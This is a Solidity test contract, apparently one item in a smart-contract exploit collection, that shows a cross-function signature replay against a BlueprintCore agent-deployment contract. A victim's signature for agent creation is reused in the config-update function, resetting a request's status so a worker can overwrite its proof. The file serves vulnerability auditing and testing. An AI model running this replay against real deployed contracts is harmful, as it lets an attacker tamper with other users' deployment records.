// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_112_L02_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    MockERC721 internal nft;
    bytes32 internal P;
    string internal cfg;
    string internal url;
    bytes32 internal requestID;
    bytes internal sig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        worker = address(0x1234);
        P = keccak256("cross-function-project");
        cfg = "base64ProposalData";
        url = "app.crestal.network";

        _setup();
        _attack();
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 1);
        blueprint.addWhitelistAddress(alice);
        blueprint.addPaymentAddress(address(mockToken));

        bytes32 digest = blueprint.getRequestDeploymentDigest(P, cfg, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);

        // Relayer submits Alice's signed agent creation (deployment request digest).
        vm.prank(bob);
        requestID = blueprint.createAgentWithWhitelistUsersWithSig(P, cfg, address(0), url, 1, sig);

        // Worker picks up and submits proof -> status GeneratedProof.
        vm.prank(worker);
        blueprint.submitDeploymentRequest(P, requestID);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(P, requestID, "proof-v1");
    }

    function _attack() private {
        (BlueprintCore.Status stBefore,) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(stBefore), uint8(BlueprintCore.Status.GeneratedProof), "precondition status");

        // Bob replays the exact same signature into the update-config entrypoint.
        bytes memory data = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), P, requestID, cfg, sig)
        );
        bool ok = _bypass("crossFunctionReplay", address(blueprint), data);
        assertTrue(ok, "cross-function replay failed");

        (BlueprintCore.Status stAfter,) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(stAfter), uint8(BlueprintCore.Status.Pickup), "status not reset to Pickup");

        // Worker can now overwrite the previously submitted proof.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(P, requestID, "proof-v2");
        assertEq(blueprint.getDeploymentProof(requestID), "proof-v2", "proof not overwritten");
    }
}
